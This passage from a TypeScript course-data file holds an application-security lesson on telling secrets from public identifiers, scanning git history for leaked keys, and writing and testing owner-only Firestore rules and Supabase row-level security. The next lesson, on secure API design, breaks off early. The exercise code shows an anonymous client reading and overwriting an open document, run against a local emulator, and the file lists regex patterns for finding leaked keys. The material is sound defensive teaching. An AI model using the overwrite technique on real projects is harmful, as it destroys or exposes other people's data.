import type { Lesson } from '../types';

/**
 * Track G — Application Security (optional module), lessons 5–8:
 * 5  Secrets, configuration, and BaaS security rules
 * 6  Secure API design: validation, webhooks, SSRF
 * 7  Supply chain and CI/CD security
 * 8  Security review and incident response (capstone)
 *
 * All exercise code was written to run locally with Node 22 and (for lesson 5)
 * a JDK 11+ for the Firestore emulator.
 */
export const security05to08: Lesson[] = [
  // ---------------------------------------------------------------------------
  // S5 — Secrets, configuration, and BaaS security rules
  // ---------------------------------------------------------------------------
  {
    week: 5,
    module: 'security',
    slug: 'security-secrets-config-baas-rules',
    title: 'Secrets, configuration, and BaaS security rules',
    track: 'security',
    secondaryTracks: ['backend'],
    topics: [
      'secrets vs public identifiers',
      'Firebase web config',
      'environment variables',
      'secret managers',
      'CI secrets',
      'git history leaks',
      'secret scanning',
      'gitleaks',
      'key rotation',
      'Firestore Security Rules',
      'request.auth',
      'owner-only rules',
      'shape validation',
      'Firebase Emulator Suite',
      'rules unit testing',
      'Supabase RLS',
    ],
    objective:
      'By the end you can tell a public identifier from a secret, find and respond to a secret leaked into git history, and write and test Firestore Security Rules that give each signed-in user access to only their own data.',
    whyItMatters:
      "With a backend-as-a-service like Firebase or Supabase, the browser talks to the database directly. There is no API server between the user and the data, so the security rules (or row-level security policies) are the only thing deciding who can read and write. Teams get this wrong in two opposite ways: they panic about a public API key that was never a secret, and they ship rules that let anyone read or overwrite everything. This repo, EngineerOS, is a working example of the second: its rules let anyone on the internet read and overwrite its single progress document.",
    explanation: [
      "Start by sorting values into two kinds. An **identifier** tells a client which project or account to talk to: a Firebase web `apiKey`, a Firestore `projectId`, a Stripe **publishable** key (`pk_...`), a Supabase anon key, a Google Maps browser key. It is designed to sit in a public JavaScript bundle, and anyone can read it in DevTools. A **secret** lets the holder act with authority: a Firebase/Google Cloud **service-account key** (a JSON file containing a private key, which bypasses all security rules via the Admin SDK), a Stripe **secret** key (`sk_live_...`, which can issue refunds and read customer data), a database password, a webhook signing secret, an OAuth client secret, a JWT signing key. The test is simple: if someone who has the value can do something you would not let an anonymous user do, it is a secret.",
      "The Firebase web config in `src/lib/firebase.ts` is the first kind. Firebase's own docs say the API key for Firebase services only identifies the project and is not used for authorisation; access is controlled by Security Rules (and optionally App Check). So committing it is fine, and rotating it fixes nothing. What you can still do with public keys is **restrict** them: in Google Cloud you can limit an API key to particular APIs and HTTP referrers, which reduces quota abuse but is not an access-control mechanism, because headers like Referer can be forged by any non-browser client. Do not paste a real key into tickets or lessons out of habit, though, even a public one; it trains everyone to stop thinking about which kind of value they are handling.",
      "Secrets live **outside the code**. Locally, they go in environment variables loaded from a gitignored `.env` file. In production they belong in a **secret manager** (Google Secret Manager, AWS Secrets Manager, Vault, or your host's encrypted env settings), which gives you access control, audit logs and versioning. In CI they go in **encrypted CI secrets** (GitHub Actions secrets or environment secrets), scoped to the jobs and environments that need them. One rule overrides all of these: **a secret must never reach a client bundle**. Bundlers make this easy to get wrong. Vite inlines every `import.meta.env.VITE_*` variable into the JavaScript at build time, so prefixing a secret with `VITE_` to make the build pass publishes it. A static site like EngineerOS on GitHub Pages has no server-side place to keep a secret at all, which is exactly why it must be designed to need none.",
      "Git never forgets. Deleting a secret in a new commit leaves it in every earlier commit, in every clone and fork, and in GitHub's caches. `git log -p --all -S 'sk_live_'` (the pickaxe) finds commits that added or removed a string anywhere in history; `-G` takes a regex. Purpose-built scanners such as **gitleaks** (open source, runs locally) scan the whole history for hundreds of key formats, and **GitHub secret scanning** does the same server-side and can block pushes that contain known token formats (push protection). The correct response to a leaked secret is always the same order: **revoke or rotate it first** (it is compromised the moment it is pushed to a public repo; automated scrapers find keys within minutes), then check the provider's logs for misuse, then clean history if you want to (with `git filter-repo` or BFG, followed by a force-push), knowing that cleaning history is housekeeping, not remediation.",
      "**Rotation** should be boring and rehearsed, not an emergency skill. Design for it: read secrets at startup (or per request from a secret manager) rather than baking them into images; support two valid keys during a transition (most providers let you create a new key before revoking the old one, and webhook verifiers can accept either of two secrets); and write down where each secret is used. A secret you are afraid to rotate because you do not know what will break is a liability on its own. Short-lived credentials (OIDC tokens from CI, workload identity, signed URLs) are better still, because there is nothing long-lived to leak; lesson S7 covers that for CI.",
      "Now the backend you did not know you had. In Firebase, **Firestore Security Rules** are evaluated by Google's servers on every client read and write. A rule has a `match` path (with wildcards like `{uid}` that bind variables), and `allow` statements for `read` (split into `get` and `list`) and `write` (split into `create`, `update` and `delete`) with a boolean condition. Rules **do not cascade**: allowing `/users/{uid}` says nothing about `/users/{uid}/notes/{id}`; and if any matching rule allows a request, it is allowed, so a broad `match /{document=**}` with `allow read: if true` silently overrides every careful rule you wrote elsewhere. Requests not allowed by anything are denied, which is the safe default.",
      "Inside a condition you have `request.auth` (null if the client is not signed in; otherwise it has `uid` and `token` claims such as `email` and `email_verified`), `request.resource.data` (the document **as it would be after** the write), `resource.data` (the document as it is now) and functions like `get()` and `exists()` to look up other documents. The canonical owner-only pattern is `match /users/{uid}/...` with `allow read, write: if request.auth != null && request.auth.uid == uid`. Because the client chooses the path, the rule must tie the path to the authenticated identity; otherwise you have rebuilt the IDOR from week 43 inside your database. Rules are also your **validation layer**: check `keys().hasOnly([...])` and `hasAll([...])` to stop mass assignment, `is string` / `is map` / `is timestamp` for types, and `.size()` for lengths. Note that Firestore enforces a hard 1 MiB document limit on its own, but you want far tighter limits for your data.",
      "Read EngineerOS's `firestore.rules` with that lens. `match /engineeros/state` with `allow read: if true` means anyone who knows the project id (which is in the public bundle) can read the learner's progress, notes and written explanations. The write rule only checks that the keys are `progress` and `savedAt` and that `progress` is a map, so anyone can overwrite the whole document with an empty map or junk; `savedAt` is not even type-checked. Deletes happen to be denied (on delete `request.resource` is null, so the condition errors, and errors deny), which is luck rather than design. The comment in the file is honest that this is a single-user app with no auth; the point of this lesson is to see that 'no auth' plus 'the database is reachable from the internet' means 'everyone is the user'. The proper fix is to add sign-in (for example Google sign-in via Firebase Auth) and move the data under `users/{uid}`.",
      "Supabase makes the same deal with different syntax. Its anon key is public; the database is Postgres; and **Row Level Security** policies are the rules. `alter table ... enable row level security` turns enforcement on (without it, the anon key can read the whole table), and a policy like `using (auth.uid() = user_id)` is the direct translation of `request.auth.uid == uid`. The habits carry across: deny by default, tie row ownership to the authenticated identity, validate shape with constraints, and test the deny paths.",
      "Rules are code, so test them like code (week 35). The **Firebase Emulator Suite** runs a local Firestore that evaluates your rules exactly like production, for free and offline (the Firestore emulator is a Java program, so you need a JDK 11 or newer). The `@firebase/rules-unit-testing` library gives you `authenticatedContext(uid)`, `unauthenticatedContext()`, `withSecurityRulesDisabled()` for seeding, and `assertSucceeds` / `assertFails`. The tests that matter most are the **deny** tests: another user cannot read, anonymous cannot write, the owner cannot write a bad shape. A rules file without deny tests is a rules file you have not verified.",
    ],
    examples: [
      {
        language: 'bash',
        title: 'Finding secrets in git history, and stopping the next one',
        code: "# 1. Was a secret EVER committed? Search every diff on every branch, not just HEAD.\ngit log -p --all -S 'sk_live_' -- .            # pickaxe: commits that added/removed the string\ngit log -p --all -G 'BEGIN (RSA |EC )?PRIVATE KEY'\ngit log --all --diff-filter=A --name-only -- '*.env' '*serviceAccount*.json' '*.pem'\n\n# 2. Scan the whole history with a purpose-built tool (runs locally, free).\n#    Install gitleaks via Homebrew, a release binary, or Docker, then:\ngitleaks git -v .          # newer versions;  older versions use: gitleaks detect -v\n\n# 3. Stop the next one before it is committed.\nprintf '.env\\n.env.*\\n!.env.example\\n*serviceAccount*.json\\n' >> .gitignore",
      },
      {
        language: 'ts',
        title: 'What Vite actually ships to the browser',
        code: "// Vite inlines import.meta.env.VITE_* into the JavaScript bundle at build time.\n// Anything with the VITE_ prefix is PUBLIC: it ships to every browser.\n\n// .env.local (gitignored)\n//   VITE_FIREBASE_PROJECT_ID=nearbrew-prod      <- identifier: fine in the bundle\n//   VITE_MAPS_BROWSER_KEY=...                   <- public, but restrict it by HTTP referrer + API\n//   STRIPE_SECRET_KEY=sk_live_...               <- NO prefix: Vite will not expose it ... but\n//                                                  a static site has no server to use it either.\n\nconst projectId = import.meta.env.VITE_FIREBASE_PROJECT_ID; // ok\n\n// The classic mistake: renaming a secret to make the build \"work\".\n//   VITE_STRIPE_SECRET_KEY=sk_live_...   <- now readable by anyone via DevTools > Sources\n// Rule of thumb: if a value would let someone act AS you (charge cards, mint tokens,\n// bypass rules), it can only live on a server, in a secret manager or CI secret.\nexport { projectId };",
      },
      {
        language: 'text',
        title: 'Owner-only Firestore rules with shape validation (used in the exercise)',
        code: "rules_version = '2';\nservice cloud.firestore {\n  match /databases/{database}/documents {\n\n    function signedIn() {\n      return request.auth != null;\n    }\n\n    function isOwner(uid) {\n      return signedIn() && request.auth.uid == uid;\n    }\n\n    // Shape + size checks for the progress document.\n    function validState(data) {\n      return data.keys().hasOnly(['progress', 'savedAt'])\n        && data.keys().hasAll(['progress', 'savedAt'])\n        && data.progress is map\n        && data.progress.size() <= 200\n        && data.savedAt is timestamp;\n    }\n\n    // One document per user: users/{uid}/engineeros/state\n    match /users/{uid}/engineeros/state {\n      allow read: if isOwner(uid);\n      allow create, update: if isOwner(uid) && validState(request.resource.data);\n      allow delete: if isOwner(uid);\n    }\n\n    // Deny everything else, including the old public engineeros/state.\n    match /{document=**} {\n      allow read, write: if false;\n    }\n  }\n}",
      },
      {
        language: 'sql',
        title: 'The same idea in Supabase: Row Level Security',
        code: "-- Supabase / Postgres equivalent of `match /users/{uid}` + `request.auth.uid == uid`.\n-- The anon key in a Supabase web app is public, exactly like a Firebase apiKey:\n-- RLS policies are what actually protect the rows.\ncreate table public.progress (\n  user_id uuid primary key references auth.users (id) on delete cascade,\n  state jsonb not null check (pg_column_size(state) < 200000),\n  saved_at timestamptz not null default now()\n);\n\nalter table public.progress enable row level security;  -- without this, the table is wide open\n\ncreate policy \"owner can read\" on public.progress\n  for select using (auth.uid() = user_id);\n\ncreate policy \"owner can insert\" on public.progress\n  for insert with check (auth.uid() = user_id);\n\ncreate policy \"owner can update\" on public.progress\n  for update using (auth.uid() = user_id) with check (auth.uid() = user_id);\n-- No delete policy => deletes are denied. No policy for anon => anon sees zero rows.",
      },
    ],
    keyTakeaways: [
      'A public identifier (Firebase web apiKey, Stripe publishable key, Supabase anon key) is designed to be in the bundle; a secret (service-account key, Stripe secret key, signing secret) lets the holder act with authority and must never reach a client or git.',
      'Anything in a client bundle is public, including every VITE_-prefixed variable.',
      'A leaked secret is rotated first and cleaned from history second; deleting it in a new commit does nothing.',
      'With a BaaS, security rules or RLS are your backend: tie the path to request.auth.uid, validate shape and size, and deny by default.',
      'Rules do not cascade, and any allowing rule wins, so one broad wildcard can undo everything else.',
      'Test rules in the emulator, and write the deny tests first.',
    ],
    prerequisites: [
      'Week 43 (web security): authentication vs authorisation, IDOR',
      'Week 35 (testing strategy): writing automated tests for both allow and deny paths',
      'Lessons S2 (authentication & sessions) and S3 (authorization) of this module',
      'Node 22 and a JDK 11+ installed locally',
    ],
    prerequisiteWeeks: [3, 35, 43],
    resources: [
      {
        title: 'Firebase: Get started with Cloud Firestore Security Rules',
        url: 'https://firebase.google.com/docs/firestore/security/get-started',
        kind: 'docs',
        note: 'Read the whole page: rule structure, match paths, and why rules do not cascade.',
        minutes: 10,
        verify: true,
      },
      {
        title: 'Firebase: Writing conditions for Cloud Firestore Security Rules',
        url: 'https://firebase.google.com/docs/firestore/security/rules-conditions',
        kind: 'docs',
        note: 'Focus on the request.auth and data validation sections (request.resource.data vs resource.data).',
        minutes: 10,
        verify: true,
      },
      {
        title: 'Firebase: Learn about using and managing API keys for Firebase',
        url: 'https://firebase.google.com/docs/projects/api-keys',
        kind: 'docs',
        note: 'Read why Firebase API keys are not secrets, and the section on restricting keys.',
        minutes: 5,
        verify: true,
      },
      {
        title: 'Firebase: Build unit tests for Security Rules',
        url: 'https://firebase.google.com/docs/rules/unit-tests',
        kind: 'docs',
        note: 'Skim the @firebase/rules-unit-testing API: initializeTestEnvironment, authenticatedContext, assertFails. Use it as reference during the exercise.',
        minutes: 5,
        verify: true,
      },
      {
        title: 'GitHub Docs: About secret scanning',
        url: 'https://docs.github.com/en/code-security/secret-scanning/about-secret-scanning',
        kind: 'docs',
        note: 'Read what secret scanning and push protection detect and what they do not.',
        minutes: 5,
        verify: true,
      },
      {
        title: 'Supabase: Row Level Security',
        url: 'https://supabase.com/docs/guides/database/postgres/row-level-security',
        kind: 'docs',
        note: 'Optional: read the first sections to see the same owner-only pattern as SQL policies.',
        minutes: 5,
        verify: true,
      },
    ],
    exercise: {
      title: 'Prove the EngineerOS rules are open, then write and test owner-only rules',
      scenario:
        "EngineerOS (this repo) syncs your progress, notes and explanations to a single Firestore document, `engineeros/state`. The app has no sign-in, and `firestore.rules` allows anyone to read that document and to overwrite it as long as the keys are `progress` and `savedAt`. You will demonstrate this against a local emulator (never against the real project), then design the rules the app would need once it gains Google sign-in, with tests that prove another user and anonymous clients are denied.",
      setup: [
        'Install Node 22 and a JDK 11 or newer (`java -version` must work). The Firestore emulator is a Java program; without Java it fails to start.',
        'Create a separate lab folder outside the repo (shown in the first starter file) so the lab dependencies do not touch the app. `@firebase/rules-unit-testing` can declare a different `firebase` peer version than the app uses, which is another reason to keep them apart.',
        'The first emulator run downloads the emulator JAR (tens of MB) once; after that it works offline.',
        'Use a project id starting with `demo-`. The emulator treats demo projects as emulator-only, so nothing can reach a real Firebase project.',
      ],
      steps: [
        'Run the setup commands from the first starter file. Copy this repo\'s `firestore.rules` into the lab as `current.rules`, then add the `firebase.json` and `vitest.config.mjs` starters.',
        'Read `current.rules` and write down, before running anything, which of these you expect to succeed for an unauthenticated client: reading `engineeros/state`; overwriting it with `{ progress: {}, savedAt: <timestamp> }`; overwriting it with a 100 KB string and `savedAt: "whenever"`; reading `other/doc`; deleting `engineeros/state`.',
        'Add `current.test.mjs` and run it with `npx firebase-tools emulators:exec --only firestore --project demo-engineeros "npx vitest run current.test.mjs"`. Compare the results with your predictions. Add a test of your own for the delete case and explain why it is denied.',
        'Open `src/state/ProgressContext.tsx` in the repo and read how a remote snapshot is applied (look for `isNewer` and `replaceState`). Write two sentences on what happens to a learner\'s local copy if a stranger writes a well-formed progress object with a far-future `updatedAt`. This is the real impact of the open write rule.',
        'Write `owner-only.rules`: data lives at `users/{uid}/engineeros/state`; only the signed-in owner can read, create, update or delete it; writes must have exactly the keys `progress` (a map with at most 200 keys) and `savedAt` (a timestamp); every other path, including the old `engineeros/state`, is denied. Try it yourself first, then compare with the starter.',
        'Add `owner-only.test.mjs`. It must prove: Alice can read and write her own state; Bob cannot read, write or delete Alice\'s; anonymous clients are denied everywhere; the legacy public document is closed; even Alice cannot write an extra key, a non-map `progress`, a string `savedAt`, or omit `savedAt`.',
        'Run the whole suite: `npx firebase-tools emulators:exec --only firestore --project demo-engineeros "npx vitest run"`. All tests must pass. Then break your rules on purpose (for example change `isOwner(uid)` to `signedIn()`) and confirm the Bob tests fail. A test you have never seen fail has not been proven to work.',
        'Write a short note in your lab folder: which values in `src/lib/firebase.ts` are identifiers and which (if any) are secrets; what you would need to add to the app (Firebase Auth with Google sign-in, a `users/{uid}` path in `src/lib/firebase.ts`, a migration of the existing document) to deploy the new rules; and what would break if you deployed the new rules before shipping sign-in.',
      ],
      starter: [
        { language: 'bash', title: 'Lab setup and run commands', code: "# A separate folder keeps the lab's dependencies out of the app.\n# (@firebase/rules-unit-testing may declare a different `firebase` peer version than the app uses.)\nmkdir ~/engineeros-rules-lab && cd ~/engineeros-rules-lab\nnpm init -y\nnpm pkg set type=module\nnpm i -D firebase @firebase/rules-unit-testing firebase-tools vitest\ncp ~/path/to/engineer-learning-guide/firestore.rules current.rules\njava -version   # the Firestore emulator is a Java program: you need a JDK/JRE 11 or newer\n\n# One-shot: start the emulator, run the tests, shut it down.\nnpx firebase-tools emulators:exec --only firestore --project demo-engineeros \"npx vitest run\"\n\n# Or keep it running in terminal 1 ...\nnpx firebase-tools emulators:start --only firestore --project demo-engineeros\n# ... and run tests in terminal 2:\nnpx vitest run" },
        { language: 'json', title: 'firebase.json (lab folder)', code: "{\n  \"emulators\": {\n    \"firestore\": { \"port\": 8080 },\n    \"ui\": { \"enabled\": false },\n    \"singleProjectMode\": true\n  }\n}" },
        { language: 'js', title: 'vitest.config.mjs (rules tests share one emulator, so run files serially)', code: "import { defineConfig } from 'vitest/config';\nexport default defineConfig({ test: { fileParallelism: false, testTimeout: 15000 } });" },
        { language: 'js', title: 'current.test.mjs: the current rules are open', code: "// Proves the CURRENT rules let an anonymous stranger read and overwrite engineeros/state.\nimport { readFileSync } from 'node:fs';\nimport { afterAll, beforeAll, beforeEach, describe, test } from 'vitest';\nimport { assertFails, assertSucceeds, initializeTestEnvironment } from '@firebase/rules-unit-testing';\nimport { doc, getDoc, setDoc, serverTimestamp } from 'firebase/firestore';\n\nlet env;\n\nbeforeAll(async () => {\n  env = await initializeTestEnvironment({\n    projectId: 'demo-engineeros', // \"demo-\" prefix: emulator-only, can never touch a real project\n    firestore: { rules: readFileSync('current.rules', 'utf8'), host: '127.0.0.1', port: 8080 },\n  });\n});\nafterAll(() => env.cleanup());\n\nbeforeEach(async () => {\n  await env.clearFirestore();\n  // Seed the learner's real-looking data, bypassing rules.\n  await env.withSecurityRulesDisabled(async (ctx) => {\n    await setDoc(doc(ctx.firestore(), 'engineeros/state'), {\n      progress: { notes: 'my private reflections on week 9' },\n      savedAt: new Date(),\n    });\n  });\n});\n\ndescribe('current firestore.rules', () => {\n  test('anyone on the internet can READ the state document', async () => {\n    const stranger = env.unauthenticatedContext().firestore();\n    const snap = await assertSucceeds(getDoc(doc(stranger, 'engineeros/state')));\n    console.log('stranger read:', snap.data().progress);\n  });\n\n  test('anyone can OVERWRITE it with an empty progress map (data loss)', async () => {\n    const stranger = env.unauthenticatedContext().firestore();\n    await assertSucceeds(setDoc(doc(stranger, 'engineeros/state'), { progress: {}, savedAt: serverTimestamp() }));\n  });\n\n  test('...or with junk, as long as the keys are right', async () => {\n    const stranger = env.unauthenticatedContext().firestore();\n    await assertSucceeds(\n      setDoc(doc(stranger, 'engineeros/state'), { progress: { pwned: 'x'.repeat(100_000) }, savedAt: 'whenever' }),\n    );\n  });\n\n  test('the catch-all does deny other paths', async () => {\n    const stranger = env.unauthenticatedContext().firestore();\n    await assertFails(getDoc(doc(stranger, 'other/doc')));\n  });\n});" },
        { language: 'js', title: 'owner-only.test.mjs: allow the owner, deny everyone else', code: "import { readFileSync } from 'node:fs';\nimport { afterAll, beforeAll, beforeEach, describe, test } from 'vitest';\nimport { assertFails, assertSucceeds, initializeTestEnvironment } from '@firebase/rules-unit-testing';\nimport { deleteDoc, doc, getDoc, serverTimestamp, setDoc } from 'firebase/firestore';\n\nlet env;\nconst ALICE = 'alice-uid';\nconst BOB = 'bob-uid';\nconst alicePath = `users/${ALICE}/engineeros/state`;\nconst valid = () => ({ progress: { week1: { done: true } }, savedAt: serverTimestamp() });\n\nbeforeAll(async () => {\n  env = await initializeTestEnvironment({\n    projectId: 'demo-engineeros-owner',\n    firestore: { rules: readFileSync('owner-only.rules', 'utf8'), host: '127.0.0.1', port: 8080 },\n  });\n});\nafterAll(() => env.cleanup());\n\nbeforeEach(async () => {\n  await env.clearFirestore();\n  await env.withSecurityRulesDisabled(async (ctx) => {\n    await setDoc(doc(ctx.firestore(), alicePath), { progress: { week1: { done: true } }, savedAt: new Date() });\n    await setDoc(doc(ctx.firestore(), 'engineeros/state'), { progress: {}, savedAt: new Date() });\n  });\n});\n\ndescribe('owner-only rules', () => {\n  test('Alice can read and write her own state', async () => {\n    const alice = env.authenticatedContext(ALICE).firestore();\n    await assertSucceeds(getDoc(doc(alice, alicePath)));\n    await assertSucceeds(setDoc(doc(alice, alicePath), valid()));\n  });\n\n  test('Bob cannot read, write or delete Alice\u2019s state', async () => {\n    const bob = env.authenticatedContext(BOB).firestore();\n    await assertFails(getDoc(doc(bob, alicePath)));\n    await assertFails(setDoc(doc(bob, alicePath), valid()));\n    await assertFails(deleteDoc(doc(bob, alicePath)));\n  });\n\n  test('anonymous clients are denied everywhere', async () => {\n    const anon = env.unauthenticatedContext().firestore();\n    await assertFails(getDoc(doc(anon, alicePath)));\n    await assertFails(setDoc(doc(anon, alicePath), valid()));\n    await assertFails(getDoc(doc(anon, 'engineeros/state')));\n  });\n\n  test('the legacy public document is now closed', async () => {\n    const alice = env.authenticatedContext(ALICE).firestore();\n    await assertFails(getDoc(doc(alice, 'engineeros/state')));\n  });\n\n  test('even the owner cannot write a bad shape', async () => {\n    const alice = env.authenticatedContext(ALICE).firestore();\n    const ref = doc(alice, alicePath);\n    await assertFails(setDoc(ref, { progress: {}, savedAt: serverTimestamp(), isAdmin: true })); // extra key\n    await assertFails(setDoc(ref, { progress: 'not a map', savedAt: serverTimestamp() }));\n    await assertFails(setDoc(ref, { progress: {}, savedAt: 'yesterday' }));\n    await assertFails(setDoc(ref, { progress: {} })); // missing savedAt\n  });\n});" },
      ],
      expected: [
        '`current.test.mjs`: all four tests pass, meaning an unauthenticated client can read the seeded notes, overwrite them with an empty map, and overwrite them with a 100 KB junk string and a string `savedAt`; only the catch-all path is denied.',
        'A delete of `engineeros/state` by an unauthenticated client fails, because `request.resource` is null on delete and the condition errors.',
        '`owner-only.test.mjs`: all five tests pass. Changing `isOwner(uid)` to `signedIn()` makes the Bob test fail.',
        'Emulator warnings about IPv6 (`::1`) ports are harmless on machines without IPv6 loopback; the tests connect to `127.0.0.1`.',
      ],
      hints: [
        'If the emulator will not start, it is almost always Java (missing or older than 11) or port 8080 already in use. Change the port in `firebase.json` and in both test files if needed.',
        '`setDoc` from the `firebase/firestore` package works with the context\'s `firestore()` object; you do not call `initializeApp` yourself.',
        'In rules, `request.resource.data` is the document after the write, merged with existing fields for an update. That is why a shape check on `request.resource.data` also catches a partial `updateDoc` that adds a forbidden key.',
        '`map.size()` counts keys, not bytes. For a byte-ish limit on strings, check `data.someField.size() <= N` on each string field.',
      ],
      verification: [
        'Both test files pass under `emulators:exec`, and you have seen the owner-only tests fail at least once against a deliberately broken rule.',
        'You can point to the exact line in this repo\'s `firestore.rules` that permits the unauthenticated read and the one that permits the overwrite.',
        'Your note classifies every field in the Firebase web config correctly and explains why rotating the apiKey would not fix the open rules.',
        'You can explain, from reading `ProgressContext.tsx`, how a malicious remote write would reach the learner\'s local copy.',
      ],
    },
    successChecklist: [
      'I ran the Firestore emulator locally and saw an unauthenticated client read and overwrite `engineeros/state` under the current rules.',
      'My owner-only rules tie `users/{uid}` to `request.auth.uid` and validate keys, types and size.',
      'I have passing tests for owner allow, other-user deny, anonymous deny, and bad-shape deny, and I have seen them fail against a broken rule.',
      'I can classify each value in `src/lib/firebase.ts` as an identifier or a secret, and say why.',
      'I can describe the leaked-secret response in order: rotate, check logs, then clean history.',
      'I have scanned at least one of my own repositories (NearBrew or freelance) with `git log -S` or gitleaks.',
    ],
    questions: [
      {
        question:
          'A teammate sees the Firebase web config in the NearBrew app bundle and opens a P1 incident: "our API key is exposed, rotate it now." What do you tell them, and what would actually be worth checking?',
        answer:
          "The Firebase web apiKey identifies the project to Google's services; it is designed to ship in client code and is not what authorises access to data, so rotating it fixes nothing and the new key would be just as public. The real question is what an anonymous or arbitrary signed-in client can do with that project, which is decided by Firestore and Storage Security Rules (and App Check, if used). So I would close the P1 and instead review the rules for open reads and writes, check the key's API and referrer restrictions to limit quota abuse, and confirm that no actual secrets, such as a service-account JSON or Stripe secret key, are in the bundle or the repository. If one of those had leaked, that would be a real incident.",
      },
      {
        question:
          'Your rules contain `match /users/{uid} { allow read, write: if request.auth.uid == uid; }` and, further down, `match /{document=**} { allow read: if request.auth != null; }`. What can a signed-in user read, and why?',
        answer:
          'Every document in the database, including other users\' `users/{uid}` documents. Firestore rules are OR-ed: if any matching `allow` statement grants the request, it is allowed, and the recursive wildcard matches every path. The careful owner-only rule is therefore irrelevant for reads by any signed-in user. The fix is to remove the broad wildcard (or make it `if false` as a catch-all deny), and to add a test where Bob reads Alice\'s document and must fail, because that test would have caught this immediately.',
      },
      {
        question:
          'A Stripe secret key was committed to a public NearBrew repo three days ago and removed in the next commit. List what you do, in order, and explain why the order matters.',
        answer:
          'First, revoke or roll the key in the Stripe dashboard right away and deploy the new key from a secret manager or environment variable, because the old key has been public for three days and automated scrapers watch public GitHub pushes, so assume it was taken. Second, review Stripe\'s logs and events for the exposure window for refunds, payouts, customer exports or API calls you do not recognise, and decide whether this is a reportable incident. Third, find out how it happened and stop it recurring: add `.env` to `.gitignore`, enable secret scanning push protection, add a pre-commit gitleaks hook. Only then, optionally, rewrite history with `git filter-repo` and force-push. Cleaning history first would waste the most important minutes, and it cannot remove the key from forks, clones or caches anyway.',
      },
    ],
    explainPrompt:
      'Explain to a mid-level frontend teammate who is about to launch a Firebase-backed NearBrew feature why "the API key is public" is not the problem and "the rules allow it" is. Use this repo\'s current firestore.rules as your example, and describe how you would prove the new rules are correct.',
    rubric: [
      'Clearly separates identifiers from secrets, with at least one correct example of each.',
      'Explains that with a BaaS the rules are the backend, and why the client choosing the path makes owner checks essential.',
      'Uses the EngineerOS rules accurately: public read, overwrite allowed with only a key check, delete denied by accident.',
      'Describes the owner-only fix including shape and size validation, not only the auth check.',
      'Describes emulator-based tests with explicit deny cases.',
      'Stays practical and calm; no exaggerated claims.',
    ],
    referenceExplanation:
      "When you use Firebase, the browser talks straight to Firestore. There is no API server of ours in between, so whatever the security rules allow, any client on the internet can do. The web config, including the apiKey, is just the project's address. It is meant to be in the bundle and anyone can read it in DevTools, so rotating it wouldn't change anything. Look at our EngineerOS rules: `engineeros/state` has `allow read: if true`, so anyone who knows the project id, which is in the bundle, can read every note I have written. The write rule only checks that the keys are `progress` and `savedAt`, so anyone can replace my progress with an empty map, and because the app treats a newer remote copy as the truth, that would also wipe my local copy. Deletes are only blocked by accident. The fix is not hiding the key. It's identity plus rules: sign users in, store data under `users/{uid}`, and allow access only when `request.auth.uid == uid`. The rules also validate the document shape and size, because they are our only server-side validation. Rules don't cascade, and any rule that allows a request wins, so one broad wildcard undoes all of it. To prove the rules work, I run the Firestore emulator locally and use `@firebase/rules-unit-testing`: Alice can read and write her own document; Bob can't touch Alice's; anonymous gets denied everywhere; Alice can't add an `isAdmin` key. Then I break the rule on purpose and watch the Bob test fail. Real secrets, like a service-account key or a Stripe secret key, never go in the app or in git. They live in a secret manager or CI secrets.",
    stretch: {
      title: 'Apply it to the real app: Google sign-in and per-user documents',
      description:
        "On a branch, add Firebase Authentication with the Google provider to EngineerOS, change `STATE_DOC` in `src/lib/firebase.ts` into a function of the signed-in uid (`users/{uid}/engineeros/state`), show a sign-in button when signed out (local-only mode still works), and migrate the existing document by reading it once while the old rule still exists and writing it to the new path. Deploy order matters: ship the client first, then deploy the owner-only rules with `firebase deploy --only firestore:rules`, then remove the legacy match. Run the Auth emulator alongside Firestore (`--only auth,firestore`) to test end to end. Keep the emulator tests in the repo and consider running them in CI.",
    },
    lightTask:
      'Spend 30 minutes on a paper review of this repo: read `firestore.rules` and `src/lib/firebase.ts`, write down which config values are identifiers and which would be secrets, list exactly what an anonymous client can do to `engineeros/state`, and write the owner-only rules for `users/{uid}/engineeros/state` with shape validation. Run `git log -p --all -S "sk_live"` (or another provider prefix you use) in your NearBrew repository.',
    intensiveExtras: [
      'Install gitleaks and scan the full history of NearBrew and one freelance repository. For every hit, decide whether it is a real secret, a public identifier or a test fixture, and rotate anything real.',
      'Extend the owner-only rules with a `users/{uid}/notes/{noteId}` collection where `text` is a string of at most 5,000 characters and `createdAt` cannot change on update (`request.resource.data.createdAt == resource.data.createdAt`), with tests.',
      'Recreate the owner-only policy in a local Supabase or plain Postgres (Docker) using RLS, and prove with `set role` and `set request.jwt.claims` (or Supabase\'s local CLI) that one user cannot select another\'s rows.',
      'Write a short rotation runbook for one real secret you own: where it is used, how to create the new one, how to deploy it with both valid, how to revoke the old one, and how to confirm nothing broke.',
    ],
    minutes: { learn: 30, practice: 60, explain: 30 },
    competencies: ['security', 'backend-services', 'databases'],
    depth: 'detailed',
  },

  // ---------------------------------------------------------------------------
  // S6 — Secure API design
  // ---------------------------------------------------------------------------
  {
    week: 6,
    module: 'security',
    slug: 'security-secure-api-design-webhooks-ssrf',
    title: 'Secure API design: validation, webhooks, and SSRF',
    track: 'security',
    secondaryTracks: ['backend'],
    topics: [
      'boundary validation',
      'allowlists',
      'schema validation',
      'size limits',
      'mass assignment',
      'error messages',
      'abuse and rate limits',
      'webhook signatures',
      'HMAC',
      'timing-safe comparison',
      'replay protection',
      'idempotent processing',
      'SSRF',
      'DNS rebinding',
      'redirect handling',
    ],
    objective:
      'By the end you can validate API input at the boundary with allowlists and size limits, implement and test a signed webhook receiver that resists tampering and replay, and build a URL-fetching endpoint that cannot be turned against your internal network.',
    whyItMatters:
      'Most API vulnerabilities come from trusting the request too much: trusting its fields (mass assignment), its size (memory and cost exhaustion), its claimed origin (unsigned webhooks), or the URL it asks you to fetch (SSRF). These are the bugs that turn a NearBrew "add a photo by URL" feature into a way to read cloud credentials, or a booking platform\'s payment webhook into a way to confirm bookings for free.',
    explanation: [
      'Week 3 taught you how to make an API pleasant; this lesson is about making it hostile-input-proof. The organising idea is the **trust boundary**: everything that arrives over the network is attacker-controlled until you have checked it, including headers, query strings, JSON bodies, uploaded files, webhook payloads and URLs. Validate **once, at the boundary**, turning `unknown` into a typed domain object (the parse-don\'t-validate idea from week 6), and let the rest of the code trust those types. Validation scattered through the business logic is validation that will be missed on the next endpoint.',
